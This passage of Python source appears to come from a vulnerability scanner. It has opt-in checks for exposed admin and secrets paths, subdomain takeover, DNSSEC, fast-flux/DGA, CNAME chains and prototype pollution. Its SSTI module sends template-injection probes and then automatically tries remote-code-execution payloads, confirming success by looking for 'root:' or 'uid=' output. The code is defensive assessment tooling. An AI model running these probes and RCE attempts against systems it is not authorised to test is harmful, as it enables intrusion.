                                {"category": category, "path": path, "error": str(exc)[:150]},
                                "info", 50))
            return

        body = r.text or ""
        detected = False

        # Category-specific detection
        if r.status_code == 200:
            if category == "admin_panel":
                detected = any(kw in body.lower() for kw in [
                    "login", "password", "username", "admin", "dashboard",
                    "logout", "sign in", "sign out", "administration"
                ])
            elif category == "payment_system":
                detected = any(kw in body.lower() for kw in [
                    "payment", "billing", "invoice", "checkout", "card",
                    "stripe", "paypal", "transaction", "subscription"
                ])
            elif category == "database_exposure":
                detected = any(kw in body.lower() for kw in [
                    "database", "table", "query", "sql", "phpmyadmin",
                    "adminer", "mysql", "postgresql", "mongodb"
                ])
            elif category == "api_gateway":
                detected = any(kw in body.lower() for kw in [
                    "swagger", "openapi", "api documentation", "endpoints",
                    "graphql", "rest api", "api gateway"
                ])
            elif category == "ci_cd":
                detected = any(kw in body.lower() for kw in [
                    "jenkins", "gitlab", "github", "bitbucket", "pipeline",
                    "build", "deploy", "artifact", "ci/cd"
                ])
            elif category == "secrets_management":
                detected = any(kw in body.lower() for kw in [
                    "vault", "secret", "credential", "key", "certificate",
                    "ssh", "tls", "token", "password"
                ])
            elif category == "internal_tools":
                detected = any(kw in body.lower() for kw in [
                    "debug", "actuator", "health", "metrics", "status",
                    "environment", "config", "internal"
                ])
            elif category == "customer_data":
                detected = any(kw in body.lower() for kw in [
                    "customer", "user", "account", "profile", "personal",
                    "pii", "gdpr", "export", "analytics"
                ])

        severity = "high" if detected else "info"
        confidence = 75 if detected else 50

        evidence.append(_ev(url, f"Crown jewel probe ({category})", body[:2000],
                            {"category": category, "path": path, "status": r.status_code, "detected": detected},
                            severity, confidence))

        if detected:
            cwe = "200"
            remediation = {
                "admin_panel": "Restrict admin panel access. Use VPN/SSH tunnel. Implement MFA.",
                "payment_system": "Ensure payment endpoints use proper auth. PCI DSS compliance.",
                "database_exposure": "Never expose database admin tools publicly. Use VPN/bastion.",
                "api_gateway": "Secure API gateway with auth. Rate limit. Monitor access.",
                "ci_cd": "Restrict CI/CD access. Use private networks. Audit permissions.",
                "secrets_management": "Never expose secrets management. Use vault with auth.",
                "internal_tools": "Restrict internal tools. Use authentication and network isolation.",
                "customer_data": "Protect customer data. Implement access controls. GDPR compliance.",
            }

            findings.append(_finding(
                f"Crown jewel exposed: {category.replace('_', ' ').title()}",
                f"High-value {category.replace('_', ' ')} accessible at {url}",
                "critical" if category in ("database_exposure", "secrets_management", "customer_data") else "high",
                85, url, cwe,
                remediation.get(category, "Restrict access to high-value assets."),
                ["https://cwe.mitre.org/data/definitions/200.html"],
                len(evidence) - 1))


class AssetGraphChecks(_Base):
    """Opt-in: Build and analyze asset relationship graph."""

    rules: list[Any] = []

    async def run(self, ctx, client):
        if not _risky_enabled("ASSET_GRAPH"):
            return ModuleOutput(status="skipped",
                                details={"reason": "opt-in via ENUMERATOR_ENABLE_ASSET_GRAPH=1"})

        try:
            from ..platform.graph import AssetGraphAnalyzer, AssetGraphBuilder, AssetGraphExporter
        except ImportError:
            return ModuleOutput(status="skipped",
                                details={"reason": "graph module not available"})

        # Build the graph
        builder = AssetGraphBuilder(ctx.db, ctx.program_id)
        graph = builder.build()

        # Analyze the graph
        analyzer = AssetGraphAnalyzer(graph)
        summary = analyzer.export_summary()

        # Export to multiple formats
        exporter = AssetGraphExporter(graph)
        exports = {
            "json": exporter.to_json(),
            "graphml": exporter.to_graphml(),
            "dot": exporter.to_dot(),
            "cytoscape": exporter.to_cytoscape(),
            "mermaid": exporter.to_mermaid(),
            "markdown": exporter.to_markdown(),
        }

        evidence, findings = [], []

        # Record graph metrics as evidence
        metrics = summary.get("metrics", {})
        evidence.append(_ev(
            ctx.asset, "Asset relationship graph built",
            json.dumps(metrics, indent=2)[:4000],
            metrics, "info", 60, "graph"))

        # Check for exposed crown jewels
        exposed_jewels = summary.get("crown_jewels", {}).get("exposed", 0)
        if exposed_jewels > 0:
            findings.append(_finding(
                "Crown jewels exposed in attack graph",
                f"{exposed_jewels} high-value assets are reachable from findings.",
                "critical", 90, ctx.asset, "200",
                "Review attack paths to crown jewels. Implement network segmentation.",
                ["https://cwe.mitre.org/data/definitions/200.html"],
                len(evidence) - 1))

        # Check for credential reuse
        cred_reuse = summary.get("credentials", {}).get("reuse_pairs", 0)
        if cred_reuse > 0:
            findings.append(_finding(
                "Credential reuse detected",
                f"{cred_reuse} pairs of credentials appear to be reused across assets.",
                "high", 80, ctx.asset, "798",
                "Enforce unique credentials per asset. Implement password rotation.",
                ["https://cwe.mitre.org/data/definitions/798.html"],
                len(evidence) - 1))

        # Check for high-risk assets
        high_risk_count = len(summary.get("high_risk_assets", []))
        if high_risk_count > 0:
            findings.append(_finding(
                "High criticality assets identified",
                f"{high_risk_count} assets have criticality >= 4.",
                "medium", 70, ctx.asset, "200",
                "Prioritize hardening of high-criticality assets.",
                ["https://cwe.mitre.org/data/definitions/200.html"],
                len(evidence) - 1))

        # Check for attack paths
        attack_paths = summary.get("attack_paths", {}).get("total", 0)
        if attack_paths > 0:
            top_path = summary.get("attack_paths", {}).get("top_paths", [])
            if top_path:
                best = top_path[0]
                findings.append(_finding(
                    "Attack paths to crown jewels found",
                    f"Found {attack_paths} attack paths. Top path: {best.get('length', 0)} steps, score {best.get('score', 0):.1f}",
                    "high", 85, ctx.asset, "200",
                    "Review and break attack paths. Implement defense in depth.",
                    ["https://cwe.mitre.org/data/definitions/200.html"],
                    len(evidence) - 1))

        return ModuleOutput(status="completed", score=30 if findings else 0,
                            details={
                                "nodes": metrics.get("nodes", 0),
                                "edges": metrics.get("edges", 0),
                                "findings": len(findings),
                                "exports": list(exports.keys()),
                            },
                            evidence=evidence, findings=findings)


class EmailTakeoverChecks(_Base):
    """Opt-in: Email provider subdomain takeover detection."""

    rules: list[Any] = []

    async def run(self, ctx, client):
        if not _risky_enabled("EMAIL_TAKEOVER"):
            return ModuleOutput(status="skipped",
                                details={"reason": "opt-in via ENUMERATOR_ENABLE_EMAIL_TAKEOVER=1"})

        try:
            from ..platform.recon.email_intel import (
                detect_email_provider,
                list_all_providers,
                verify_email_takeover,
            )
        except ImportError:
            return ModuleOutput(status="skipped",
                                details={"reason": "email_intel module not available"})

        evidence, findings = [], []
        targets = [t["value"] for t in ctx.db.list_targets(ctx.program_id, limit=500)]

        # Get DNS records for all targets
        dns_records = ctx.db.list_dns_for_targets(targets, limit=5000)
        by_host: dict[str, list[dict]] = {}
        for r in dns_records:
            host = str(r.get("asset_value") or "")
            by_host.setdefault(host, []).append(r)

        # Detect email providers from DNS
        for host, records in by_host.items():
            detected = detect_email_provider(records)
            for det in detected:
                provider_id = det["provider_id"]
                provider_name = det["provider_name"]
                confidence = det["confidence"]
                matches = det["matches"]

                # Record evidence of provider detection
                evidence.append(_ev(
                    host, f"Email provider detected: {provider_name}",
                    f"CNAME: {len(matches.get('cname', []))}, MX: {len(matches.get('mx', []))}, TXT: {len(matches.get('txt', []))}",
                    {"provider": provider_id, "confidence": confidence, "matches": matches},
                    "info", 70, "email"))

                # Verify takeover via HTTP
                verify_result = await verify_email_takeover(ctx, client, host, provider_id)

                if verify_result.get("verified"):
                    # Record verification evidence
                    for check in verify_result.get("checks", []):
                        tc = check.get("takeover_check", {})
                        if tc.get("vulnerable"):
                            evidence.append(_ev(
                                host, f"Email takeover verified: {provider_name}",
                                f"Vulnerable endpoint: {check.get('url')} (status: {check.get('status')})",
                                {"provider": provider_id, "url": check.get("url"), "status": check.get("status"),
                                 "indicators": tc.get("indicators_found")},
                                "critical", 95, "email"))

                            findings.append(_finding(
                                f"Email provider takeover: {provider_name}",
                                f"Subdomain {host} points to {provider_name} but the domain is unclaimed/available for takeover.",
                                "critical", 95, host, "200",
                                f"Claim the domain in {provider_name} or remove the DNS records pointing to it.",
                                ["https://cwe.mitre.org/data/definitions/200.html"],
                                len(evidence) - 1))

        return ModuleOutput(status="completed", score=40 if findings else 0,
                            details={
                                "targets_scanned": len(targets),
                                "providers_checked": len(list_all_providers()),
                                "findings": len(findings),
                            },
                            evidence=evidence, findings=findings)


class DnssecChecks(_Base):
    """Opt-in: DNSSEC validation and analysis."""

    rules: list[Any] = []

    async def run(self, ctx, client):
        if not _risky_enabled("DNSSEC"):
            return ModuleOutput(status="skipped",
                                details={"reason": "opt-in via ENUMERATOR_ENABLE_DNSSEC=1"})

        try:
            from ..platform.recon.dnssec_intel import (
                DnssecStatus,
                analyze_algorithm,
                check_key_rollover,
                check_nsec3_parameters,
                parse_dnskey_record,
                parse_ds_record,
                parse_nsec3_record,
                parse_rrsig_record,
                validate_chain_of_trust,
            )
        except ImportError:
            return ModuleOutput(status="skipped",
                                details={"reason": "dnssec_intel module not available"})

        evidence, findings = [], []
        targets = [t["value"] for t in ctx.db.list_targets(ctx.program_id, limit=500)]

        # Get DNS records for all targets
        dns_records = ctx.db.list_dns_for_targets(targets, limit=5000)
        by_host: dict[str, list[dict]] = {}
        for r in dns_records:
            host = str(r.get("asset_value") or "")
            by_host.setdefault(host, []).append(r)

        for host, records in by_host.items():
            # Extract DNSSEC records
            dnskey_records = []
            ds_records = []
            rrsig_records = []
            nsec3_records = []

            for r in records:
                rtype = str(r.get("record_type") or "").upper()
                value = str(r.get("value") or "")

                if rtype == "DNSKEY":
                    parsed = parse_dnskey_record(value)
                    if parsed:
                        parsed["source_record"] = r
                        dnskey_records.append(parsed)
                elif rtype == "DS":
                    parsed = parse_ds_record(value)
                    if parsed:
                        parsed["source_record"] = r
                        ds_records.append(parsed)
                elif rtype == "RRSIG":
                    parsed = parse_rrsig_record(value)
                    if parsed:
                        parsed["source_record"] = r
                        rrsig_records.append(parsed)
                elif rtype in ("NSEC3", "NSEC3PARAM"):
                    parsed = parse_nsec3_record(value)
                    if parsed:
                        parsed["source_record"] = r
                        nsec3_records.append(parsed)

            if not dnskey_records and not ds_records:
                # No DNSSEC records - insecure
                evidence.append(_ev(
                    host, "DNSSEC not deployed", "Zone is unsigned",
                    {"status": DnssecStatus.INSECURE.value}, "info", 60, "dnssec"))
                findings.append(_finding(
                    f"DNSSEC not deployed: {host}",
                    f"The zone {host} does not have DNSSEC enabled. No DNSKEY or DS records found.",
                    "medium", 70, host, "326",
                    "Enable DNSSEC for this zone. Generate KSK/ZSK key pair, sign zone, and publish DS to parent.",
                    ["https://cwe.mitre.org/data/definitions/326.html"],
                    len(evidence) - 1))
                continue

            # Analyze algorithms
            all_algorithms = set()
            for r in dnskey_records:
                all_algorithms.add(r.get("algorithm"))
            for r in ds_records:
                all_algorithms.add(r.get("algorithm"))

            weak_algos = []
            for algo in all_algorithms:
                analysis = analyze_algorithm(algo)
                if analysis["strength"] == "weak":
                    weak_algos.append(analysis)
                    evidence.append(_ev(
                        host, f"Weak DNSSEC algorithm: {analysis['name']}",
                        f"Algorithm {algo} ({analysis['name']}) is weak/deprecated",
                        {"algorithm": algo, "analysis": analysis}, "high", 85, "dnssec"))
                    findings.append(_finding(
                        f"Weak DNSSEC algorithm: {analysis['name']}",
                        f"Zone {host} uses deprecated algorithm {analysis['name']} ({algo}).",
                        "high", 85, host, "326",
                        analysis["recommendation"] or "Upgrade to RSASHA256 (8), ECDSAP256SHA256 (13), or ED25519 (15).",
                        ["https://cwe.mitre.org/data/definitions/326.html"],
                        len(evidence) - 1))

            # Check key rollover
            rollover = check_key_rollover(dnskey_records)
            if rollover["issues"]:
                for issue in rollover["issues"]:
                    evidence.append(_ev(
                        host, "DNSSEC key rollover issue", issue,
                        {"ksk_count": rollover["ksk_count"], "zsk_count": rollover["zsk_count"]},
                        "medium", 70, "dnssec"))

            # Check NSEC3
            if nsec3_records:
                nsec3_check = check_nsec3_parameters(nsec3_records)
                if not nsec3_check["secure"]:
                    for issue in nsec3_check["issues"]:
                        evidence.append(_ev(
                            host, "NSEC3 configuration issue", issue,
                            nsec3_check["parameters"], "medium", 70, "dnssec"))
                        findings.append(_finding(
                            f"NSEC3 misconfiguration: {host}",
                            f"NSEC3 parameter issue: {issue}",
                            "medium", 70, host, "326",
                            "Review NSEC3 parameters: use iterations 1-5000, salt >= 8 chars, disable Opt-Out.",
                            ["https://cwe.mitre.org/data/definitions/326.html"],
                            len(evidence) - 1))

            # Validate chain of trust
            chain_result = validate_chain_of_trust(host, dnskey_records, ds_records)
            if not chain_result["valid"]:
                for issue in chain_result["issues"]:
                    evidence.append(_ev(
                        host, "DNSSEC chain of trust broken", issue,
                        {"chain": chain_result["chain"]}, "critical", 90, "dnssec"))
                    findings.append(_finding(
                        f"DNSSEC chain of trust broken: {host}",
                        f"Chain validation failed: {issue}",
                        "critical", 90, host, "326",
                        "Fix DS/DNSKEY mismatch. Ensure DS in parent matches KSK in child zone.",
                        ["https://cwe.mitre.org/data/definitions/326.html"],
                        len(evidence) - 1))

            # Check for RRSIG expiration
            from datetime import UTC, datetime
            for rrsig in rrsig_records:
                exp_str = rrsig.get("expiration", "")
                if exp_str:
                    try:
                        # RRSIG expiration format: YYYYMMDDHHMMSS
                        exp_dt = datetime.strptime(exp_str, "%Y%m%d%H%M%S")
                        now = datetime.now(UTC)
                        if exp_dt < now:
                            evidence.append(_ev(
                                host, "RRSIG expired", f"Signature for {rrsig.get('type_covered')} expired",
                                {"expiration": exp_str, "type_covered": rrsig.get("type_covered")},
                                "high", 85, "dnssec"))
                            findings.append(_finding(
                                f"Expired RRSIG: {host}",
                                f"RRSIG for {rrsig.get('type_covered')} expired on {exp_str}",
                                "high", 85, host, "326",
                                "Resign zone immediately. Expired signatures cause validation failures.",
                                ["https://cwe.mitre.org/data/definitions/326.html"],
                                len(evidence) - 1))
                    except ValueError:
                        pass

        return ModuleOutput(status="completed", score=50 if findings else 0,
                            details={
                                "targets_scanned": len(targets),
                                "zones_with_dnssec": sum(1 for h, r in by_host.items()
                                                         if any(str(x.get("record_type", "")).upper() in ("DNSKEY", "DS")
                                                                for x in r)),
                                "findings": len(findings),
                            },
                            evidence=evidence, findings=findings)


class FastFluxDgaChecks(_Base):
    """Opt-in: Fast Flux and DGA (Domain Generation Algorithm) detection."""

    rules: list[Any] = []

    async def run(self, ctx, client):
        if not _risky_enabled("FASTFLUX_DGA"):
            return ModuleOutput(status="skipped",
                                details={"reason": "opt-in via ENUMERATOR_ENABLE_FASTFLUX_DGA=1"})

        try:
            from ..platform.recon.fastflux_dga import (
                detect_dga,
                detect_fast_flux_from_dnsdb,
                is_legitimate_high_entropy,
            )
        except ImportError:
            return ModuleOutput(status="skipped",
                                details={"reason": "fastflux_dga module not available"})

        evidence, findings = [], []
        targets = [t["value"] for t in ctx.db.list_targets(ctx.program_id, limit=500)]

        # Get DNS records for all targets
        dns_records = ctx.db.list_dns_for_targets(targets, limit=5000)

        # Group by host
        by_host: dict[str, list[dict]] = {}
        for r in dns_records:
            host = str(r.get("asset_value") or "")
            by_host.setdefault(host, []).append(r)

        # Fast Flux detection from DNS records
        for host, records in by_host.items():
            ff_indicator = detect_fast_flux_from_dnsdb(host, records)
            if ff_indicator and ff_indicator.flux_score > 30:
                # Skip known legitimate high-entropy domains (CDNs)
                if is_legitimate_high_entropy(host):
                    continue

                evidence.append(_ev(
                    host, f"Fast Flux suspected (score: {ff_indicator.flux_score:.0f})",
                    "; ".join(ff_indicator.evidence),
                    {
                        "ip_count": ff_indicator.ip_count,
                        "unique_asns": ff_indicator.unique_asns,
                        "unique_countries": ff_indicator.unique_countries,
                        "ttl_min": ff_indicator.ttl_min,
                        "ttl_max": ff_indicator.ttl_max,
                        "ttl_avg": ff_indicator.ttl_avg,
                        "flux_score": ff_indicator.flux_score,
                    },
                    "high" if ff_indicator.flux_score > 60 else "medium",
                    80 if ff_indicator.flux_score > 60 else 65, "dns"))

                findings.append(_finding(
                    f"Fast Flux behavior detected: {host}",
                    f"Domain {host} resolves to {ff_indicator.ip_count} IPs with low TTL ({ff_indicator.ttl_avg:.0f}s avg). "
                    f"Flux score: {ff_indicator.flux_score:.0f}/100. {'; '.join(ff_indicator.evidence)}",
                    "high" if ff_indicator.flux_score > 60 else "medium",
                    80 if ff_indicator.flux_score > 60 else 65, host, "326",
                    "Investigate domain for botnet/C2 infrastructure. Block at DNS firewall.",
                    ["https://cwe.mitre.org/data/definitions/326.html"],
                    len(evidence) - 1))

        # DGA detection on all discovered domains
        all_domains = list(by_host.keys())
        if all_domains:
            dga_indicators = detect_dga(all_domains)

            for dga in dga_indicators:
                if dga.likely_dga and not is_legitimate_high_entropy(dga.domain):
                    evidence.append(_ev(
                        dga.domain, f"DGA suspected (score: {dga.dga_score:.0f})",
                        f"Entropy: {dga.entropy:.2f}, Length: {dga.length}, "
                        f"CV ratio: {dga.consonant_vowel_ratio:.2f}, "
                        f"Dict match: {dga.dictionary_match:.2f}, "
                        f"N-gram: {dga.ngram_score:.2f}" + (f", Family: {dga.dga_family}" if dga.dga_family else ""),
                        {
                            "entropy": dga.entropy,
                            "length": dga.length,
                            "consonant_vowel_ratio": dga.consonant_vowel_ratio,
                            "dictionary_match": dga.dictionary_match,
                            "ngram_score": dga.ngram_score,
                            "dga_score": dga.dga_score,
                            "dga_family": dga.dga_family,
                        },
                        "high" if dga.dga_score > 70 else "medium",
                        85 if dga.dga_score > 70 else 70, "dns"))

                    findings.append(_finding(
                        f"DGA-generated domain suspected: {dga.domain}",
                        f"Domain {dga.domain} has characteristics of algorithmically generated domain "
                        f"(DGA score: {dga.dga_score:.0f}/100). "
                        f"Entropy: {dga.entropy:.2f}, Length: {dga.length}. "
                        f"{'Matched family: ' + dga.dga_family if dga.dga_family else 'No known family match.'}",
                        "high" if dga.dga_score > 70 else "medium",
                        85 if dga.dga_score > 70 else 70, dga.domain, "326",
                        "Block domain at DNS firewall. Investigate for malware C2 communication.",
                        ["https://cwe.mitre.org/data/definitions/326.html"],
                        len(evidence) - 1))

        return ModuleOutput(status="completed", score=45 if findings else 0,
                            details={
                                "targets_scanned": len(targets),
                                "domains_analyzed": len(all_domains),
                                "fast_flux_candidates": sum(1 for h, r in by_host.items()
                                                            if detect_fast_flux_from_dnsdb(h, r)
                                                            and detect_fast_flux_from_dnsdb(h, r).flux_score > 30),
                                "dga_candidates": sum(1 for d in detect_dga(all_domains) if d.likely_dga),
                                "findings": len(findings),
                            },
                            evidence=evidence, findings=findings)


class CnameChainChecks(_Base):
    """Opt-in: CNAME chain loop detection and hijacking risk analysis."""

    rules: list[Any] = []

    async def run(self, ctx, client):
        if not _risky_enabled("CNAME_CHAIN"):
            return ModuleOutput(status="skipped",
                                details={"reason": "opt-in via ENUMERATOR_ENABLE_CNAME_CHAIN=1"})

        try:
            from ..platform.recon.cname_analysis import (
                analyze_cname_security,
            )
        except ImportError:
            return ModuleOutput(status="skipped",
                                details={"reason": "cname_analysis module not available"})

        evidence, findings = [], []
        targets = [t["value"] for t in ctx.db.list_targets(ctx.program_id, limit=500)]

        # Get DNS records for all targets
        dns_records = ctx.db.list_dns_for_targets(targets, limit=5000)

        # Analyze CNAME security
        analysis = analyze_cname_security(dns_records)

        # Report loops
        for loop in analysis.get("loops", []):
            evidence.append(_ev(
                loop["entry_point"], "CNAME loop detected",
                f"Loop: {' -> '.join(loop['loop'])} (length: {loop['length']})",
                {"loop": loop["loop"], "entry_point": loop["entry_point"],
                 "length": loop["length"], "severity": loop["severity"]},
                "critical", 95, "dns"))

            findings.append(_finding(
                f"CNAME loop: {loop['entry_point']}",
                f"CNAME chain forms a loop: {' -> '.join(loop['loop'])}. "
                f"Loop length: {loop['length']}. This causes resolution failures.",
                "critical", 95, loop["entry_point"], "326",
                "Fix DNS configuration. Remove circular CNAME references.",
                ["https://cwe.mitre.org/data/definitions/326.html"],
                len(evidence) - 1))

        # Report dangling chains
        for domain, chain_info in analysis.get("chains", {}).items():
            if chain_info.get("dangling"):
                evidence.append(_ev(
                    domain, "Dangling CNAME chain",
                    f"CNAME chain ({chain_info['cname_count']} hops) ends at {chain_info['final_target']} with no A/AAAA records",
                    {"chain": chain_info["chain"], "final_target": chain_info["final_target"],
                     "cname_count": chain_info["cname_count"]},
                    "high", 85, "dns"))

                findings.append(_finding(
                    f"Dangling CNAME chain: {domain}",
                    f"Domain {domain} has a CNAME chain of {chain_info['cname_count']} hops "
                    f"ending at {chain_info['final_target']} which has no A/AAAA records. "
                    f"This causes resolution failures and potential takeover risk.",
                    "high", 85, domain, "326",
                    "Ensure final CNAME target has valid A/AAAA records. Remove or fix dangling CNAMEs.",
                    ["https://cwe.mitre.org/data/definitions/326.html"],
                    len(evidence) - 1))

        # Report deep chains
        for domain, chain_info in analysis.get("chains", {}).items():
            if chain_info.get("cname_count", 0) > 8:
                evidence.append(_ev(
                    domain, "Excessively deep CNAME chain",
                    f"CNAME chain has {chain_info['cname_count']} hops (recommended max: 8)",
                    {"chain": chain_info["chain"], "cname_count": chain_info["cname_count"]},
                    "medium", 70, "dns"))

                findings.append(_finding(
                    f"Deep CNAME chain: {domain}",
                    f"Domain {domain} has a CNAME chain of {chain_info['cname_count']} hops. "
                    f"Deep chains increase resolution latency and failure risk.",
                    "medium", 70, domain, "326",
                    "Flatten CNAME chain. Use direct A/AAAA records where possible.",
                    ["https://cwe.mitre.org/data/definitions/326.html"],
                    len(evidence) - 1))

        # Report external CNAME risks
        for risk in analysis.get("external_risks", []):
            evidence.append(_ev(
                risk["source"], "External CNAME target",
                f"CNAME points to external domain {risk['target']} ({risk['target_root']})",
                {"source": risk["source"], "target": risk["target"],
                 "target_root": risk["target_root"], "risk": risk["risk"]},
                "medium", 75, "dns"))

            findings.append(_finding(
                f"External CNAME target: {risk['source']}",
                f"Domain {risk['source']} CNAME points to external domain {risk['target']} "
                f"({risk['target_root']}). If the target is unclaimed, this enables subdomain takeover.",
                "medium", 75, risk["source"], "326",
                "Verify ownership of external CNAME target. Monitor for takeover risk.",
                ["https://cwe.mitre.org/data/definitions/326.html"],
                len(evidence) - 1))

        stats = analysis.get("statistics", {})
        return ModuleOutput(status="completed", score=40 if findings else 0,
                            details={
                                "targets_scanned": len(targets),
                                "total_chains": stats.get("total_chains", 0),
                                "loops_detected": stats.get("loops_detected", 0),
                                "dangling_chains": stats.get("dangling_chains", 0),
                                "deep_chains": stats.get("deep_chains", 0),
                                "external_risks": stats.get("external_cname_risks", 0),
                                "max_chain_length": stats.get("max_chain_length", 0),
                                "findings": len(findings),
                            },
                            evidence=evidence, findings=findings)


class SstiChecks(_Base):
    """Opt-in: Server-Side Template Injection (SSTI) advanced payloads and detection."""

    rules: list[Any] = []

    async def run(self, ctx, client):
        if not _risky_enabled("SSTI"):
            return ModuleOutput(status="skipped",
                                details={"reason": "opt-in via ENUMERATOR_ENABLE_SSTI=1"})

        try:
            from ..platform.recon.ssti_payloads import (
                SSTI_PAYLOADS,
                TemplateEngine,
                detect_engine_from_error,
                detect_engine_from_response,
            )
        except ImportError:
            return ModuleOutput(status="skipped",
                                details={"reason": "ssti_payloads module not available"})

        evidence, findings = [], []
        targets = [t["value"] for t in ctx.db.list_targets(ctx.program_id, limit=200)]

        # Get endpoints that might be vulnerable to SSTI
        endpoints = ctx.db.list_api_endpoints(ctx.program_id, limit=500)

        # Parameters that commonly accept template input
        template_params = [
            "template", "tmpl", "tpl", "view", "page", "content",
            "message", "body", "subject", "email", "html", "text",
            "format", "layout", "theme", "skin", "render",
            "q", "query", "search", "filter", "sort", "order",
            "data", "input", "payload", "json", "xml", "yaml",
        ]

        tested = 0
        for ep in endpoints:
            if tested >= 50:  # Limit tests
                break

            url = ep.get("url") or ""
            method = ep.get("method", "GET").upper()
            params = ep.get("params", [])

            # Find template-like parameters
            test_params = [p for p in params if any(tp in p.lower() for tp in template_params)]
            if not test_params and method == "GET":
                # Test common params
                test_params = template_params[:5]

            for param in test_params:
                if tested >= 50:
                    break

                # Test with basic probes for each engine
                test_payloads = [
                    ("{{7*7}}", "jinja2/twig/mustache"),
                    ("${7*7}", "freemarker/velocity/mako/thymeleaf/pug/ejs/dot/nunjucks"),
                    ("#{7*7}", "pug"),
                    ("<%= 7*7 %>", "ejs/erb"),
                    ("@(7*7)", "razor"),
                    ("{{ 7 | times: 7 }}", "liquid"),
                    ("= 7*7", "slim"),
                ]

                for payload, engines in test_payloads:
                    if tested >= 50:
                        break

                    test_url = f"{url}?{param}={payload}" if method == "GET" else url
                    test_data = {param: payload} if method == "POST" else None

                    try:
                        if method == "GET":
                            r = await client.get(test_url)
                        else:
                            r = await client.post(test_url, json=test_data)

                        tested += 1
                        body = r.text[:5000]

                        # Check for successful evaluation
                        if "49" in body and "7*7" not in body:
                            # Arithmetic was evaluated!
                            detected_engines = detect_engine_from_response(body)
                            if not detected_engines:
                                detected_engines = [e.strip() for e in engines.split("/")]

                            evidence.append(_ev(
                                url, f"SSTI detected via {param}",
                                f"Payload: {payload}, Engine(s): {', '.join(detected_engines)}",
                                {"parameter": param, "payload": payload,
                                 "engines": detected_engines, "status": r.status_code},
                                "critical", 90, "injection"))

                            findings.append(_finding(
                                f"SSTI vulnerability: {url}",
                                f"Parameter '{param}' is vulnerable to Server-Side Template Injection. "
                                f"Payload '{payload}' was evaluated (result: 49). "
                                f"Detected engine(s): {', '.join(detected_engines)}",
                                "critical", 90, url, "1336",
                                "Use sandboxed template engines. Validate/sanitize user input. "
                                "Disable dangerous functions (exec, eval, system). Use logic-less templates where possible.",
                                ["https://cwe.mitre.org/data/definitions/1336.html"],
                                len(evidence) - 1))

                            # Try RCE payloads for detected engines
                            for engine_name in detected_engines:
                                try:
                                    engine = TemplateEngine(engine_name.lower())
                                    rce_payloads = [p for p in SSTI_PAYLOADS.get(engine, []) if p.rce]
                                    for rce_payload in rce_payloads[:2]:  # Limit RCE tests
                                        if "sleep" in rce_payload.payload.lower():
                                            continue  # Skip blind in active scan
                                        rce_url = f"{url}?{param}={rce_payload.payload}" if method == "GET" else url
                                        rce_data = {param: rce_payload.payload} if method == "POST" else None
                                        try:
                                            if method == "GET":
                                                rr = await client.get(rce_url)
                                            else:
                                                rr = await client.post(rce_url, json=rce_data)
                                            if "root:" in rr.text or "uid=" in rr.text or "gid=" in rr.text:
                                                evidence.append(_ev(
                                                    url, f"SSTI RCE confirmed: {engine_name}",
                                                    f"RCE payload executed successfully: {rce_payload.name}",
                                                    {"parameter": param, "payload": rce_payload.payload,
                                                     "engine": engine_name, "output": rr.text[:1000]},
                                                    "critical", 95, "injection"))
                                                findings.append(_finding(
                                                    f"SSTI RCE: {url}",
                                                    f"Remote Code Execution confirmed via SSTI in parameter '{param}'. "
                                                    f"Engine: {engine_name}, Payload: {rce_payload.name}",
                                                    "critical", 95, url, "1336",
                                                    "Immediate action required. Patch template engine. Restrict template capabilities.",
                                                    ["https://cwe.mitre.org/data/definitions/1336.html"],
                                                    len(evidence) - 1))
                                                break
                                        except Exception:
                                            pass
                                except ValueError:
                                    pass

                            break  # Found SSTI, no need to test more payloads for this param

                        # Check for error messages revealing engine
                        detected_engines = detect_engine_from_error(body)
                        if detected_engines:
                            evidence.append(_ev(
                                url, f"Template engine disclosed via error: {param}",
                                f"Engine(s): {', '.join([e.value for e in detected_engines])}",
                                {"parameter": param, "engines": [e.value for e in detected_engines],
                                 "error_sample": body[:500]},
                                "medium", 70, "injection"))

                    except Exception as e:
                        evidence.append(_ev(
                            url, f"SSTI test error on {param}",
                            str(e), {"parameter": param}, "info", 30, "injection"))

        # Test WAF bypass techniques on known vulnerable params (if any found)
        # This would be more sophisticated in practice

        return ModuleOutput(status="completed", score=50 if findings else 0,
                            details={
                                "targets_scanned": len(targets),
                                "endpoints_tested": len(endpoints),
                                "parameters_tested": tested,
                                "findings": len(findings),
                            },
                            evidence=evidence, findings=findings)


class PrototypePollutionChecks(_Base):
    """Opt-in: Prototype Pollution detection for JavaScript/Node.js applications."""

    rules: list[Any] = []

    async def run(self, ctx, client):
        if not _risky_enabled("PROTOTYPE_POLLUTION"):
            return ModuleOutput(status="skipped",
                                details={"reason": "opt-in via ENUMERATOR_ENABLE_PROTOTYPE_POLLUTION=1"})

        try:
            from ..platform.recon.prototype_pollution import (
                PrototypePollutionVector,
                check_library_version,
                detect_pollution_in_response,
                generate_pollution_test_payloads,
            )
        except ImportError:
            return ModuleOutput(status="skipped",
                                details={"reason": "prototype_pollution module not available"})

        evidence, findings = [], []
        targets = [t["value"] for t in ctx.db.list_targets(ctx.program_id, limit=200)]
        endpoints = ctx.db.list_api_endpoints(ctx.program_id, limit=500)

        tested = 0
        for ep in endpoints:
            if tested >= 30:
                break

            url = ep.get("url") or ""
            method = ep.get("method", "GET").upper()
            params = ep.get("params", [])

            # Test all parameters for prototype pollution
            for param in params:
                if tested >= 30:
                    break

                test_payloads = generate_pollution_test_payloads()

                for payload in test_payloads[:10]:  # Limit per param
                    if tested >= 30:
                        break

                    test_url = f"{url}?{param}={json.dumps(payload)}" if method == "GET" else url
                    test_data = {param: payload} if method == "POST" else None

                    try:
                        if method == "GET":
                            r = await client.get(test_url)
                        else:
                            r = await client.post(test_url, json=test_data)

                        tested += 1
                        body = r.text[:5000]

                        # Check for pollution in response
                        if detect_pollution_in_response(body, payload):
                            # Identify vector
                            vector = PrototypePollutionVector.PROTO_POLLUTION
                            if "constructor" in str(payload):
                                vector = PrototypePollutionVector.CONSTRUCTOR_POLLUTION

                            evidence.append(_ev(
                                url, f"Prototype Pollution detected via {param}",
                                f"Payload: {json.dumps(payload)[:500]}",
                                {"parameter": param, "payload": payload,
                                 "vector": vector.value, "status": r.status_code},
                                "high", 85, "injection"))

                            findings.append(_finding(
                                f"Prototype Pollution: {url}",
                                f"Parameter '{param}' is vulnerable to Prototype Pollution. "
                                f"Payload {json.dumps(payload)[:200]} was reflected/processed. "
                                f"Vector: {vector.value}",
                                "high", 85, url, "1321",
                                "Use Object.freeze(Object.prototype). Avoid recursive merge with user input. "
